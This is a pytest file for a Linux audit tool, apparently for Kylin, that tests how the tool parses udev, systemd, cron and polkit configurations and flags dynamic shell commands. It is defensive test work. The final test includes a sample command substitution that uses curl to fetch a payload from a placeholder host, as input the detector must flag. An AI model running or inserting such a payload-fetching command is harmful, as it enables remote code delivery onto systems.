import ast
import os
import sys
import types
import xml.etree.ElementTree as ET
from contextlib import contextmanager
from pathlib import Path

import pytest

from kylin_audit.collector.scripts import (
    CAPABILITY_SCRIPT,
    CRON_SCRIPT,
    DEVICE_SCRIPT,
    POLKIT_SCRIPT,
    UDEV_SCRIPT,
)


def test_capability_script_parses_as_python_38() -> None:
    ast.parse(CAPABILITY_SCRIPT, feature_version=(3, 8))


def _udev_namespace() -> dict:
    source = UDEV_SCRIPT.rsplit("\nentries = []", 1)[0]
    namespace: dict = {}
    exec(compile(source, "<udev-script>", "exec"), namespace)
    return namespace


def _device_namespace() -> dict:
    tree = ast.parse(DEVICE_SCRIPT)
    env_keys = next(
        node
        for node in tree.body
        if isinstance(node, ast.Assign)
        and any(getattr(target, "id", None) == "ENV_KEYS" for target in node.targets)
    )
    read_sysfs = next(
        node
        for node in tree.body
        if isinstance(node, ast.FunctionDef) and node.name == "read_sysfs_data"
    )
    module = ast.Module(body=[env_keys, read_sysfs], type_ignores=[])
    namespace: dict = {"os": os}
    exec(compile(module, "<device-script-fragment>", "exec"), namespace)
    return namespace


@pytest.mark.parametrize(
    "command",
    [
        "/usr/bin/udevadm trigger $env{DEVNAME}",
        "/usr/bin/logger --tag=udev %k",
    ],
)
def test_udev_command_arguments_allow_rule_substitutions(command: str) -> None:
    namespace = _udev_namespace()
    namespace["add_file_issues"] = lambda *args, **kwargs: None

    problems, reviews = namespace["evaluate_command"](command)

    assert problems == []
    assert reviews == []


def test_udev_program_path_with_substitution_needs_review() -> None:
    namespace = _udev_namespace()
    namespace["add_file_issues"] = lambda *args, **kwargs: None

    problems, reviews = namespace["evaluate_command"](
        "/usr/lib/udev/$env{HELPER} $env{DEVNAME}"
    )

    assert problems == []
    assert reviews == ["程序路径含变量或命令替换：/usr/lib/udev/$env{HELPER}"]


def test_udev_shell_command_needs_review() -> None:
    namespace = _udev_namespace()
    namespace["add_file_issues"] = lambda *args, **kwargs: None

    problems, reviews = namespace["evaluate_command"](
        "/bin/sh -c 'logger $env{DEVNAME}'"
    )

    assert problems == []
    assert reviews == ["通过 shell -c 执行动态命令：/bin/sh -c 'logger $env{DEVNAME}'"]


@pytest.mark.parametrize(
    "command",
    [
        "/bin/sh -c 'echo enable > /sys/module/demo/parameters/enabled'",
        "/bin/sh -c '/usr/bin/systemctl is-active kdump.service || true'",
        "/bin/sh -c \"printf '%s' static\"",
    ],
)
def test_udev_static_shell_command_is_not_dynamic(command: str) -> None:
    namespace = _udev_namespace()
    namespace["add_file_issues"] = lambda *args, **kwargs: None

    problems, reviews = namespace["evaluate_command"](command)

    assert problems == []
    assert reviews == []


def test_udev_shell_command_with_udev_substitution_needs_review() -> None:
    namespace = _udev_namespace()
    namespace["add_file_issues"] = lambda *args, **kwargs: None

    problems, reviews = namespace["evaluate_command"]("/bin/sh -c 'logger %k'")

    assert problems == []
    assert reviews == ["通过 shell -c 执行动态命令：/bin/sh -c 'logger %k'"]


@pytest.mark.parametrize(
    "command",
    [
        "/bin/sh -c 'logger %s{devpath}'",
        "/bin/sh -c 'logger %S'",
    ],
)
def test_udev_shell_command_with_extended_substitution_needs_review(command: str) -> None:
    namespace = _udev_namespace()
    namespace["add_file_issues"] = lambda *args, **kwargs: None

    problems, reviews = namespace["evaluate_command"](command)

    assert problems == []
    assert reviews == ["通过 shell -c 执行动态命令：" + command]


def test_missing_sysfs_subsystem_link_does_not_emit_literal_name(
    tmp_path: Path,
) -> None:
    namespace = _device_namespace()

    attributes = namespace["read_sysfs_data"]("char", 240, 7, root=str(tmp_path))

    assert "subsystem" not in attributes


from kylin_audit.collector.scripts import SYSTEMD_SCRIPT


def test_systemd_script_parses_as_python_38() -> None:
    ast.parse(SYSTEMD_SCRIPT, feature_version=(3, 8))


@contextmanager
def _linux_stub_modules():
    added = []
    for name in ("grp", "pwd"):
        if name in sys.modules:
            continue
        module = types.ModuleType(name)
        module.getgrnam = lambda value: (_ for _ in ()).throw(KeyError(value))
        module.getpwnam = lambda value: (_ for _ in ()).throw(KeyError(value))
        sys.modules[name] = module
        added.append(name)
    try:
        yield
    finally:
        for name in added:
            del sys.modules[name]


def _systemd_namespace() -> dict:
    source = SYSTEMD_SCRIPT.rsplit("\ntry:\n    main()", 1)[0]
    namespace: dict = {}
    with _linux_stub_modules():
        exec(compile(source, "<systemd-script>", "exec"), namespace)
    return namespace


def _systemd_record() -> dict:
    return {
        "id": "demo.service",
        "canonical": "demo.service",
        "names": ["demo.service"],
        "fragment_path": "/etc/systemd/system/demo.service",
        "dropin_paths": [],
        "active_state": "active",
        "sub_state": "running",
        "unit_file_state": "enabled",
        "masked": False,
        "root": True,
        "fields": {},
        "exec": [],
        "issues": [],
        "path_refs": [],
    }


def test_systemd_norm_path_collapses_multiple_leading_slashes() -> None:
    namespace = _systemd_namespace()
    norm_path = namespace["norm_path"]

    assert norm_path("//") == "/"
    assert norm_path("///") == "/"
    assert norm_path("//var//lib/../lib/demo") == "/var/lib/demo"
    assert norm_path("relative//path") == "relative//path"


def test_systemd_logical_lines_joins_continuations() -> None:
    namespace = _systemd_namespace()
    text = (
        "ExecStart=/usr/bin/demo \\\n"
        "  --flag\n"
        "# comment\n"
        "ExecStop=/bin/true\n"
        "ExecReload=/bin/true \\\n"
    )

    lines = namespace["logical_lines"](text)

    assert lines == [
        "ExecStart=/usr/bin/demo  --flag",
        "# comment",
        "ExecStop=/bin/true",
        "ExecReload=/bin/true ",
    ]


def test_systemd_logical_lines_only_joins_odd_backslashes() -> None:
    namespace = _systemd_namespace()

    lines = namespace["logical_lines"](
        "ExecStart=/usr/bin/demo C:\\\\path\nExecStop=/bin/true\n"
    )

    assert len(lines) == 2


def test_systemd_parse_unit_file_collects_wanted_fields(tmp_path: Path) -> None:
    namespace = _systemd_namespace()
    unit = tmp_path / "demo.service"
    unit.write_text(
        "[Unit]\n"
        "Description=demo\n"
        "[Service]\n"
        "ExecStart=/usr/bin/demo \\\n"
        "  --flag\n"
        "User=demo\n"
        "Environment=DEMO=1\n"
        "[Install]\n"
        "WantedBy=multi-user.target\n",
        encoding="utf-8",
    )

    assignments = namespace["parse_unit_file"](str(unit))

    assert assignments == [
        ("ExecStart", "/usr/bin/demo  --flag"),
        ("User", "demo"),
    ]


def test_systemd_merge_fields_applies_dropin_overrides(tmp_path: Path) -> None:
    namespace = _systemd_namespace()
    base = tmp_path / "demo.service"
    base.write_text(
        "[Service]\n"
        "ExecStart=/usr/bin/demo-base --one\n"
        "EnvironmentFile=/etc/default/base\n"
        "User=demo\n",
        encoding="utf-8",
    )
    dropin = tmp_path / "override.conf"
    dropin.write_text(
        "[Service]\n"
        "ExecStart=\n"
        "ExecStart=/usr/bin/demo-override\n"
        "EnvironmentFile=-/etc/default/override\n"
        "User=root\n",
        encoding="utf-8",
    )

    fields, errors = namespace["merge_fields"]([str(base), str(dropin)])

    assert errors == []
    assert fields["ExecStart"] == ["/usr/bin/demo-override"]
    assert fields["EnvironmentFile"] == [
        "/etc/default/base",
        "-/etc/default/override",
    ]
    assert fields["User"] == ["root"]


def test_systemd_merge_fields_reports_unreadable_files() -> None:
    namespace = _systemd_namespace()

    fields, errors = namespace["merge_fields"](["/nonexistent/demo.service"])

    assert fields == {}
    assert len(errors) == 1
    assert errors[0][0] == "/nonexistent/demo.service"


def test_systemd_collect_exec_resolves_absolute_command() -> None:
    namespace = _systemd_namespace()
    record = _systemd_record()

    executions = namespace["collect_exec"](
        record,
        {"ExecStart": ["-/usr/bin/demo --flag"]},
    )

    assert executions[0]["command"] == "/usr/bin/demo"
    assert executions[0]["arguments"] == ["--flag"]
    assert executions[0]["scope"] == "main"
    assert record["path_refs"] == [
        {
            "path": "/usr/bin/demo",
            "field": "ExecStart",
            "role": "executable",
            "scope": "main",
            "optional": False,
            "privileged": False,
        }
    ]


def test_systemd_collect_exec_resolves_bare_command() -> None:
    namespace = _systemd_namespace()
    namespace["resolve_bare_executable"] = lambda name: (
        f"/usr/bin/{name}" if name == "demo" else None
    )
    record = _systemd_record()

    namespace["collect_exec"](record, {"ExecStart": ["demo --flag"]})

    assert record["exec"][0]["command"] == "/usr/bin/demo"
    assert record["issues"] == []


def test_systemd_collect_exec_resolves_relative_script_against_working_directory() -> None:
    namespace = _systemd_namespace()
    record = _systemd_record()

    executions = namespace["collect_exec"](
        record,
        {
            "WorkingDirectory": ["/opt/maodou"],
            "ExecStart": ["/opt/maodou/.venv/bin/python main.py"],
        },
    )

    assert executions[0]["script"] == "/opt/maodou/main.py"
    assert record["issues"] == []
    assert any(
        ref["path"] == "/opt/maodou/main.py" and ref["role"] == "script"
        for ref in record["path_refs"]
    )


def test_systemd_collect_exec_keeps_relative_script_unresolved_without_static_workdir() -> None:
    namespace = _systemd_namespace()
    record = _systemd_record()

    executions = namespace["collect_exec"](
        record,
        {
            "WorkingDirectory": ["/opt/%i"],
            "ExecStart": ["/opt/maodou/.venv/bin/python main.py"],
        },
    )

    assert executions[0]["script"] == "main.py"
    assert record["issues"][0]["kind"] == "unresolved_path"


def test_systemd_collect_exec_prefers_extended_fields() -> None:
    namespace = _systemd_namespace()
    record = _systemd_record()

    executions = namespace["collect_exec"](
        record,
        {
            "ExecStart": ["/usr/bin/plain"],
            "ExecStartEx": ["/usr/bin/extended"],
        },
    )

    assert [item["command"] for item in executions] == ["/usr/bin/extended"]
    assert executions[0]["field"] == "ExecStartEx"


def test_systemd_collect_exec_marks_shell_interpolation() -> None:
    namespace = _systemd_namespace()
    record = _systemd_record()

    executions = namespace["collect_exec"](
        record,
        {"ExecStart": ["/bin/sh -c 'logger $MAINPID'"]},
    )

    assert executions[0]["shell"] is True
    assert executions[0]["shell_c"] is True
    assert executions[0]["dynamic_shell"] is True
    assert record["issues"][0]["kind"] == "shell_interpolation"


def test_systemd_collect_exec_unresolved_bare_command_needs_review() -> None:
    namespace = _systemd_namespace()
    namespace["resolve_bare_executable"] = lambda name: None
    record = _systemd_record()

    namespace["collect_exec"](record, {"ExecStart": ["demo --flag"]})

    assert record["exec"][0]["command"] == ""
    assert record["issues"][0]["kind"] == "unresolved_path"


def test_systemd_collect_field_refs_records_resolved_paths() -> None:
    namespace = _systemd_namespace()
    record = _systemd_record()

    namespace["collect_field_refs"](
        record,
        {
            "EnvironmentFile": ["-/etc/default/demo", "/run/demo.env"],
            "WorkingDirectory": ["/var/lib/demo"],
            "StateDirectory": ["demo"],
            "CacheDirectory": ["demo/cache"],
            "ReadWritePaths": ["-/srv/demo"],
            "UMask": ["0777"],
        },
    )

    refs = {
        (item["field"], item["role"], item["path"]): item
        for item in record["path_refs"]
    }
    assert ("EnvironmentFile", "environment_file", "/etc/default/demo") in refs
    assert refs[("EnvironmentFile", "environment_file", "/etc/default/demo")][
        "optional"
    ] is True
    assert ("EnvironmentFile", "environment_file", "/run/demo.env") in refs
    assert ("WorkingDirectory", "working_directory", "/var/lib/demo") in refs
    assert ("StateDirectory", "directory", "/var/lib/demo") in refs
    assert ("CacheDirectory", "directory", "/var/cache/demo/cache") in refs
    assert ("ReadWritePaths", "read_write_path", "/srv/demo") in refs
    assert record["issues"] == []


def test_systemd_collect_field_refs_flags_dynamic_paths() -> None:
    namespace = _systemd_namespace()
    record = _systemd_record()

    namespace["collect_field_refs"](
        record,
        {
            "EnvironmentFile": ["/etc/default/%N"],
            "WorkingDirectory": ["/var/lib/*"],
            "StateDirectory": ["demo-$USER"],
            "ReadWritePaths": ["/srv/%i"],
        },
    )

    kinds = [item["kind"] for item in record["issues"]]
    assert kinds.count("dynamic_path") == 4
    assert all(item["role"] for item in record["issues"])


def test_systemd_collect_field_refs_flags_invalid_umask() -> None:
    namespace = _systemd_namespace()
    record = _systemd_record()

    namespace["collect_field_refs"](record, {"UMask": ["not-octal"]})

    assert record["issues"][0]["kind"] == "unresolved_value"
    assert record["issues"][0]["role"] == "umask"


def test_systemd_collect_field_refs_flags_filesystem_view() -> None:
    namespace = _systemd_namespace()
    record = _systemd_record()

    namespace["collect_field_refs"](record, {"RootDirectory": ["/srv/chroot"]})

    assert record["issues"][0]["kind"] == "filesystem_view"
    assert record["issues"][0]["role"] == "filesystem"

class _FakeProcess:
    def __init__(self, returncode: int, stdout: str = "", stderr: str = "") -> None:
        self.returncode = returncode
        self.stdout = stdout
        self.stderr = stderr


def test_systemd_show_unit_falls_back_to_cat_for_bare_template() -> None:
    namespace = _systemd_namespace()
    calls = []

    def fake_systemctl(args):
        calls.append(list(args))
        if args[0] == "show":
            return _FakeProcess(
                1,
                stderr="Unit name getty@.service is neither a valid invocation ID nor unit name.",
            )
        return _FakeProcess(
            0,
            stdout=(
                "# /lib/systemd/system/getty@.service\n"
                "# /etc/systemd/system/getty@.service.d/override.conf\n"
                "[Service]\n"
            ),
        )

    namespace["systemctl"] = fake_systemctl

    props = namespace["show_unit"]("getty@.service")

    assert props["FragmentPath"] == "/lib/systemd/system/getty@.service"
    assert props["DropInPaths"] == "/etc/systemd/system/getty@.service.d/override.conf"
    assert props["_Template"] == "1"
    assert [call[0] for call in calls] == ["show", "cat"]


def test_systemd_show_unit_does_not_fallback_for_regular_service() -> None:
    namespace = _systemd_namespace()
    calls = []

    def fake_systemctl(args):
        calls.append(list(args))
        return _FakeProcess(1, stderr="Unit demo.service not found.")

    namespace["systemctl"] = fake_systemctl

    with pytest.raises(RuntimeError, match="not found"):
        namespace["show_unit"]("demo.service")

    assert [call[0] for call in calls] == ["show"]


def test_systemd_show_unit_reports_template_cat_failure() -> None:
    namespace = _systemd_namespace()

    def fake_systemctl(args):
        if args[0] == "show":
            return _FakeProcess(1, stderr="invalid template name")
        return _FakeProcess(1, stderr="cat failed")

    namespace["systemctl"] = fake_systemctl

    with pytest.raises(RuntimeError, match="systemctl cat 回退失败"):
        namespace["show_unit"]("getty@.service")


def test_cron_script_parses_as_python_38() -> None:
    ast.parse(CRON_SCRIPT, feature_version=(3, 8))


def _cron_namespace() -> dict:
    source = CRON_SCRIPT.rsplit("\ndef main():", 1)[0]
    namespace: dict = {}
    with _linux_stub_modules():
        exec(compile(source, "<cron-script>", "exec"), namespace)
    return namespace


@pytest.mark.parametrize(
    "command",
    [
        "/bin/bash /usr/bin/os_check_timezone_for_rsyslog.sh 1>/dev/null 2>&1",
        "/usr/bin/bash -e /usr/bin/os_check_timezone_for_rsyslog.sh",
        "/bin/sh --noprofile --norc /usr/bin/os_check_timezone_for_rsyslog.sh",
    ],
)
def test_cron_command_target_extracts_shell_script_target(command: str) -> None:
    namespace = _cron_namespace()

    target, run_parts, interpreter = namespace["command_target"](command)

    assert target == "/usr/bin/os_check_timezone_for_rsyslog.sh"
    assert run_parts is False
    assert interpreter.split("/")[-1] in {"bash", "sh"}


def test_cron_command_target_keeps_shell_for_inline_command() -> None:
    namespace = _cron_namespace()

    target, run_parts, interpreter = namespace["command_target"](
        "/bin/bash -c 'echo hello'"
    )

    assert target == "/bin/bash"
    assert run_parts is False
    assert interpreter == "/bin/bash"


def test_cron_command_target_extracts_run_parts_dir_from_shell_expression() -> None:
    namespace = _cron_namespace()

    target, run_parts, interpreter = namespace["command_target"](
        "test -x /usr/sbin/anacron || "
        "{ cd / && run-parts --report /etc/cron.daily; }"
    )

    assert target == "/etc/cron.daily"
    assert run_parts is True
    assert interpreter == ""


def test_cron_command_target_ignores_command_v_probe_and_resolves_real_target() -> None:
    namespace = _cron_namespace()
    namespace["resolve_command_path"] = (
        lambda name, search_path: "/usr/lib/sysstat/" + name
        if name == "debian-sa1"
        else name
    )

    target, run_parts, interpreter = namespace["command_target"](
        "command -v debian-sa1 > /dev/null && debian-sa1 1 1",
        "/usr/lib/sysstat:/usr/bin:/bin",
    )

    assert target == "/usr/lib/sysstat/debian-sa1"
    assert run_parts is False
    assert interpreter == ""


def test_cron_command_target_skips_timeout_duration() -> None:
    namespace = _cron_namespace()

    target, run_parts, interpreter = namespace["command_target"](
        "/usr/bin/timeout -s TERM 30 /usr/local/sbin/backup --run"
    )

    assert target == "/usr/local/sbin/backup"
    assert run_parts is False
    assert interpreter == ""


def test_polkit_script_parses_as_python_36() -> None:
    ast.parse(POLKIT_SCRIPT, feature_version=(3, 6))


def _polkit_namespace() -> dict:
    source = POLKIT_SCRIPT.rsplit("\ninventory()", 1)[0]
    namespace: dict = {}
    exec(compile(source, "<polkit-script>", "exec"), namespace)
    return namespace


def test_polkit_parse_policy_node_reads_exec_path_and_argv() -> None:
    namespace = _polkit_namespace()
    root = ET.fromstring(
        """
        <policyconfig>
          <action id="org.kylin.uninstaller.action">
            <defaults><allow_any>yes</allow_any></defaults>
            <annotate key="org.freedesktop.policykit.exec.path">/usr/bin/rm</annotate>
            <annotate key="org.freedesktop.policykit.exec.argv1">-f</annotate>
          </action>
          <action id="org.vendor.no-exec">
            <defaults><allow_any>no</allow_any></defaults>
          </action>
        </policyconfig>
        """
    )

    details = namespace["parse_policy_node"](root)

    assert details == {
        "org.kylin.uninstaller.action": {
            "exec_path": "/usr/bin/rm",
            "exec_argv": ["-f"],
        }
    }


def test_polkit_parse_policy_file_reports_malformed_xml(tmp_path: Path) -> None:
    namespace = _polkit_namespace()
    path = tmp_path / "broken.policy"
    path.write_text("<policyconfig><action id='x'></policyconfig>", encoding="utf-8")

    details, error = namespace["parse_policy_file"](str(path))

    assert details == {}
    assert error


def test_polkit_run_pkaction_accepts_valid_stdout_on_nonzero_exit() -> None:
    namespace = _polkit_namespace()

    class FakeSubprocess:
        SubprocessError = RuntimeError
        PIPE = object()

        @staticmethod
        def run(*args, **kwargs):
            return types.SimpleNamespace(
                returncode=1,
                stdout="org.test.action:\n  implicit any: auth_admin\n",
                stderr="",
            )

    namespace["subprocess"] = FakeSubprocess

    actions, error = namespace["run_pkaction"]()

    assert error is None
    assert actions == {"org.test.action": {"any": "auth_admin"}}


def test_polkit_run_pkaction_reports_nonzero_without_actions() -> None:
    namespace = _polkit_namespace()

    class FakeSubprocess:
        SubprocessError = RuntimeError
        PIPE = object()

        @staticmethod
        def run(*args, **kwargs):
            return types.SimpleNamespace(returncode=1, stdout="", stderr="")

    namespace["subprocess"] = FakeSubprocess

    actions, error = namespace["run_pkaction"]()

    assert actions == {}
    assert error == "pkaction 退出码 1"


def test_systemd_privileged_exec_prefix_is_recorded() -> None:
    namespace = _systemd_namespace()
    record = _systemd_record()

    parsed = namespace["parse_command"](
        "+/opt/demo/app --flag",
        "ExecStart",
        "main",
        record,
    )

    assert parsed["privileged"] is True
    assert any(
        ref["path"] == "/opt/demo/app" and ref["privileged"]
        for ref in record["path_refs"]
    )


def test_systemd_normal_exec_is_not_privileged() -> None:
    namespace = _systemd_namespace()
    record = _systemd_record()

    parsed = namespace["parse_command"](
        "/opt/demo/app",
        "ExecStop",
        "auxiliary",
        record,
    )

    assert parsed["privileged"] is False
    assert any(
        ref["path"] == "/opt/demo/app" and not ref["privileged"]
        for ref in record["path_refs"]
    )
def test_systemd_has_dynamic_strips_known_distro_probes() -> None:
    has_dynamic = _systemd_namespace()["has_dynamic"]

    for fragment in (
        "$(basename $(cat /etc/X11/default-display-manager 2>/dev/null))",
        "$(cat /etc/X11/default-display-manager 2>/dev/null)",
        "$(id -u)",
        "$(id -g)",
    ):
        assert not has_dynamic("/usr/bin/demo " + fragment)


def test_systemd_has_dynamic_keeps_unknown_shell_syntax_dynamic() -> None:
    has_dynamic = _systemd_namespace()["has_dynamic"]

    assert has_dynamic("/usr/bin/demo $UNKNOWN")
    assert has_dynamic("/usr/bin/demo %i")
    assert has_dynamic("`id`")
    assert has_dynamic("$(curl http://example.invalid/payload)")
